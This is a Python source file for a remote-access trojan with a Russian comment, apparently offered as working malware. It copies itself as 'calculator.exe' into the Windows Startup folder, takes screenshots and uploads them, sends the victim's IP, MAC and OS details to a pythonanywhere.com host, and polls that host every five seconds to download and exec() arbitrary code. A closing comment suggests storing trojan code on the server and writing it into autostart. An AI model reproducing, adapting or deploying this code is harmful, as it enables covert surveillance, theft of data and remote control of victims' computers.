import requests
import time
from PIL import ImageGrab as ig
import socket
from uuid import getnode as get_mac
import getpass
import os
import shutil

def path_to_start_folder():
    try:
        username = getpass.getuser()
        script_name = "calculator.exe"
        filename = os.path.abspath(script_name)
        file_path = sys.argv
        dir_name = f'C:/Users/{username}/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/'
        shutil.copy(filename, dir_name)


    except:
        pass




def screenshot():
    try:
        image = ig.grab().save('1.png')
        image_send = requests.post('https://theyablo4ko.pythonanywhere.com/tools/screenshot',
                                   files={
                                       'image': open('1.png', 'rb')
                                   })
    except:
        pass

    try:
        ip = socket.gethostbyname(socket.getfqdn())
        mac = get_mac()
        ost = platform.uname()
        info = requests.get('https://theyablo4ko.pythonanywhere.com/tools/infowrite',
                            params={
                                'ip': str(socket.gethostbyname(socket.getfqdn())),
                                'mac': str(get_mac()),
                                'ost': str(platform.uname())
                            })
    except:
        pass

def exec_code():
    try:
        code_download = requests.get('https://theyablo4ko.pythonanywhere.com/code_to_exec/')
        try:
            exec(code_download.text)
        except:
            pass
        stop_cycle = requests.get('https://theyablo4ko.pythonanywhere.com/tools',
                                    params={'id': "99"})
    except:
        pass


while True:
    tool_id = requests.get('https://theyablo4ko.pythonanywhere.com/tools')
    print(tool_id, type(tool_id), tool_id.text)
    if str(tool_id.text) == '1':
        screenshot()
    if str(tool_id.text) == '2':
        exec_code()
    time.sleep(5)
    path_to_start_folder()

# подсказка
# exec(str(многострочный код(можно положить на сервере код трояна и потом его перезаписать в авто запуск)))
# eval(выполняет однострочный код)




